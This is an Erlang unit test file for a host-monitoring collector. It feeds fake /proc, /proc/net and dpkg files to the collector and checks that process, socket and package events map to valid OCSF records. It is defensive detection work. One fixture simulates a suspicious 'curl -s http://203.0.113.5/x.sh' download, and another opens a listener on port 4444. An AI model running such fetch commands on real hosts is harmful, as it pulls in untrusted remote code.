%% SPDX-FileCopyrightText: 2026 The Antodon authors
%% SPDX-License-Identifier: Apache-2.0
%%
%% collect_host_test.erl — the process, socket and package collectors on
%% fake /proc, /proc/net and dpkg files; every record maps to valid OCSF.
-module(collect_host_test).
-include_lib("eunit/include/eunit.hrl").
-include_lib("kernel/include/file.hrl").

%% -- pure ----------------------------------------------------------------------

stat_test() ->
    {ok, #{name := <<"tricky ) (name">>, ppid := 77, start := 123456}} =
        collect_proc:stat(<<"4242 (tricky ) (name) S 77 4242 4242 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 123456 1000 10 18446744073709551615">>),
    ?assertEqual(error, collect_proc:stat(<<"garbage">>)).

addr_test() ->
    ?assertEqual({<<"127.0.0.1">>, 22}, collect_sockets:addr(<<"0100007F:0016">>)),
    ?assertEqual({<<"10.20.30.40">>, 1884}, collect_sockets:addr(<<"281E140A:075C">>)),
    ?assertEqual({<<"::">>, 9320}, collect_sockets:addr(<<"00000000000000000000000000000000:2468">>)),
    ?assertEqual({<<"::1">>, 80}, collect_sockets:addr(<<"00000000000000000000000001000000:0050">>)),
    ?assertEqual({<<"127.0.0.1">>, 443}, collect_sockets:addr(<<"0000000000000000FFFF00000100007F:01BB">>)).

dpkg_test() ->
    St = <<"Package: openssh-server\nStatus: install ok installed\nArchitecture: amd64\nVersion: 1:9.6p1-3ubuntu13.16\n"
           "Description: secure shell\n continued line: not a field\n\n"
           "Package: gone\nStatus: deinstall ok config-files\nArchitecture: amd64\nVersion: 1.0\n\n"
           "Package: half\nStatus: install ok half-installed\nVersion: 2\n">>,
    ?assertEqual(#{{<<"openssh-server">>, <<"amd64">>} => <<"1:9.6p1-3ubuntu13.16">>}, collect_packages:parse_dpkg(St)).

snap_test() ->
    Out = <<"Name       Version   Rev    Tracking       Publisher   Notes\n"
            "core22     20240111  1122   latest/stable  canonical✓  base\n"
            "tailscale  1.76.1    168    latest/stable  tailscale   -\n"/utf8>>,
    ?assertEqual(#{{<<"core22">>, <<"snap">>} => <<"20240111 (1122)">>,
                   {<<"tailscale">>, <<"snap">>} => <<"1.76.1 (168)">>}, collect_packages:parse_snap(Out)).

%% -- collectors on fake files ---------------------------------------------------

collectors_test_() ->
    {foreach, fun setup/0, fun cleanup/1, [
        fun processes/1,
        fun sockets/1,
        fun packages/1
    ]}.

setup() ->
    Dir = filename:join(element(2, file:get_cwd()),
                        "_build/test/host_" ++ integer_to_list(erlang:unique_integer([positive]))),
    ok = filelib:ensure_path(Dir),
    ok = file:write_file(filename:join(Dir, "passwd"), <<"root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n">>),
    application:set_env(collect, passwd, filename:join(Dir, "passwd")),
    case whereis(collect_sink) of undefined -> ok; Old -> gen_server:stop(Old) end,
    {ok, S} = collect_sink:start_link(), unlink(S),
    Dir.

cleanup(Dir) ->
    [catch gen_server:stop(N) || N <- [collect_proc, collect_sockets, collect_packages, collect_sink], whereis(N) =/= undefined],
    application:unset_env(collect, passwd),
    file:del_dir_r(Dir).

processes(Dir) ->
    ?_test(begin
        Proc = filename:join(Dir, "proc"),
        proc(Proc, 1, 0, 100, <<"systemd">>, <<"/sbin/init">>, 0),
        proc(Proc, 900, 1, 200, <<"sshd">>, <<"sshd: alice [priv]">>, 0),
        {ok, P} = collect_proc:start_link(#{proc_root => Proc, proc_poll_ms => 50, sink => {collect_sink, deliver}}),
        unlink(P),
        wait(fun() -> maps:get(polls, collect_proc:status()) >= 1 end),
        %% after the baseline: a shell, a kernel thread, a reused pid
        proc(Proc, 1001, 900, 300, <<"bash">>, <<"-bash">>, 1000),
        proc(Proc, 77, 2, 310, <<"kworker/0:1">>, <<>>, 0),
        wait(fun() -> maps:get(started, collect_proc:status()) =:= 1 end),
        proc(Proc, 900, 1, 400, <<"curl">>, <<"curl -s http://203.0.113.5/x.sh">>, 1000),
        wait(fun() -> maps:get(started, collect_proc:status()) =:= 2 end),
        [R1, R2] = collect_sink:recent(2),
        ?assertMatch(#{type := process_started, fields := #{pid := 1001, ppid := 900, user := <<"alice">>, uid := 1000,
                       cmdline := <<"-bash">>, parent_name := <<"sshd">>}}, R1),   %% its parent when it started
        ?assertMatch(#{fields := #{pid := 900, cmdline := <<"curl -s http://203.0.113.5/x.sh">>, parent_name := <<"systemd">>}}, R2),
        [valid(R) || R <- [R1, R2]],
        {ok, E} = ocsf:from_record(R2),
        #{<<"class_uid">> := 1007, <<"actor">> := #{<<"process">> := #{<<"pid">> := 1, <<"name">> := <<"systemd">>}},
          <<"process">> := #{<<"user">> := #{<<"name">> := <<"alice">>}}} = E,
        <<"os-linux">> = ocsf:component(E),
        %% health: ok while polling, down when polls stop coming
        application:set_env(collect, sources, [proc]),
        #{proc := #{state := ok}} = collect:health(),
        #{proc := #{state := down}} = collect:health(erlang:system_time(millisecond) + 60_000),
        gen_server:stop(collect_proc),
        #{proc := #{state := down, reason := <<"not running">>}} = collect:health(),
        application:unset_env(collect, sources)
    end).

sockets(Dir) ->
    ?_test(begin
        Net = filename:join(Dir, "net"),
        ok = filelib:ensure_path(Net),
        Hdr = <<"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n">>,
        Line = fun(N, L, R, St, Uid) ->
                   io_lib:format("   ~b: ~s ~s ~s 00000000:00000000 00:00000000 00000000  ~b        0 ~b 1 0 100 0 0 10 0~n",
                                 [N, L, R, St, Uid, 1000 + N])
               end,
        Write = fun(Lines) ->
                    ok = file:write_file(filename:join(Net, "tcp"), [Hdr | Lines]),
                    [ok = file:write_file(filename:join(Net, F), Hdr) || F <- ["tcp6", "udp", "udp6"]]
                end,
        Ssh = Line(0, "00000000:0016", "00000000:0000", "0A", 0),
        Write([Ssh]),
        {ok, P} = collect_sockets:start_link(#{net_root => Net, sockets_poll_ms => 50, sink => {collect_sink, deliver}}),
        unlink(P),
        wait(fun() -> maps:get(polls, collect_sockets:status()) >= 1 end),
        %% a new listener on all interfaces, an inbound ssh session, an outbound connection
        Back = Line(1, "00000000:115C", "00000000:0000", "0A", 1000),
        Inbound = Line(2, "0500000A:0016", "0900710B:A000", "01", 0),
        Out = Line(3, "0500000A:D431", "057112C6:01BB", "01", 1000),
        Write([Ssh, Back, Inbound, Out]),
        wait(fun() -> maps:get(outbound_new, collect_sockets:status()) =:= 1 end),
        timer:sleep(150),                                        %% more polls: nothing repeats
        Write([Ssh, Inbound, Out]),
        wait(fun() -> maps:get(listen_closed, collect_sockets:status()) =:= 1 end),
        #{listen_opened := 1, outbound_new := 1} = collect_sockets:status(),
        Rs = collect_sink:recent(10),
        [Opened] = [R || #{type := listen_opened} = R <- Rs],
        ?assertMatch(#{fields := #{port := 4444, ip := <<"0.0.0.0">>, all_interfaces := true, user := <<"alice">>}}, Opened),
        [O] = [R || #{type := outbound_new} = R <- Rs],
        ?assertMatch(#{fields := #{dst_ip := <<"198.18.113.5">>, dst_port := 443, src_port := 54321}}, O),
        [valid(R) || R <- Rs],
        {ok, E} = ocsf:from_record(O),
        #{<<"class_uid">> := 4001, <<"activity_id">> := 1, <<"connection_info">> := #{<<"direction_id">> := 2}} = E
    end).

packages(Dir) ->
    ?_test(begin
        Status = filename:join(Dir, "status"),
        Pkg = fun(N, V) -> ["Package: ", N, "\nStatus: install ok installed\nArchitecture: amd64\nVersion: ", V, "\n\n"] end,
        ok = file:write_file(Status, [Pkg("openssl", "3.0.13-0ubuntu3.4"), Pkg("telnetd", "0.17-44")]),
        ok = file:write_file_info(Status, #file_info{mtime = {{2026, 10, 1}, {0, 0, 0}}}),
        {ok, P} = collect_packages:start_link(#{dpkg_status => Status, packages_poll_ms => 50, snap => false,
                                                 sink => {collect_sink, deliver}}),
        unlink(P),
        wait(fun() -> maps:get(dpkg_packages, collect_packages:status()) =:= 2 end),
        ok = file:write_file(Status, [Pkg("openssl", "3.0.13-0ubuntu3.5"), Pkg("nmap", "7.94")]),
        ok = file:write_file_info(Status, #file_info{mtime = {{2026, 10, 2}, {0, 0, 0}}}),
        wait(fun() -> maps:get(delivered, collect_packages:status()) =:= 3 end),
        Rs = collect_sink:recent(3),
        Types = lists:sort([{T, maps:get(name, F)} || #{type := T, fields := F} <- Rs]),
        ?assertEqual([{package_changed, <<"openssl">>}, {package_installed, <<"nmap">>},
                      {package_removed, <<"telnetd">>}], Types),
        [Ch] = [R || #{type := package_changed} = R <- Rs],
        ?assertMatch(#{fields := #{version := <<"3.0.13-0ubuntu3.5">>, old_version := <<"3.0.13-0ubuntu3.4">>}}, Ch),
        [valid(R) || R <- Rs],
        {ok, E} = ocsf:from_record(Ch),
        #{<<"class_uid">> := 6002, <<"activity_id">> := 8, <<"app">> := #{<<"name">> := <<"openssl">>}} = E
    end).

%% -- helpers -------------------------------------------------------------------


proc(Root, Pid, PPid, Start, Name, Cmd, Uid) ->
    D = filename:join(Root, integer_to_list(Pid)),
    ok = filelib:ensure_path(D),
    ok = file:write_file(filename:join(D, "stat"),
                         io_lib:format("~b (~s) S ~b ~b ~b 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 ~b 1000 10 0~n",
                                       [Pid, Name, PPid, Pid, Pid, Start])),
    ok = file:write_file(filename:join(D, "cmdline"), binary:replace(Cmd, <<" ">>, <<0>>, [global])),
    ok = file:write_file(filename:join(D, "status"), io_lib:format("Name:\t~s~nUid:\t~b\t~b\t~b\t~b~n", [Name, Uid, Uid, Uid, Uid])).

valid(R) ->
    {ok, E} = ocsf:from_record(R),
    ?assertEqual({maps:get(type, R), ok}, {maps:get(type, R), ocsf_validate:validate(E)}).

wait(F) -> wait(F, 100).
wait(F, 0) -> ?assert(F());
wait(F, N) ->
    case catch F() of
        true -> ok;
        _ -> timer:sleep(30), wait(F, N - 1)
    end.
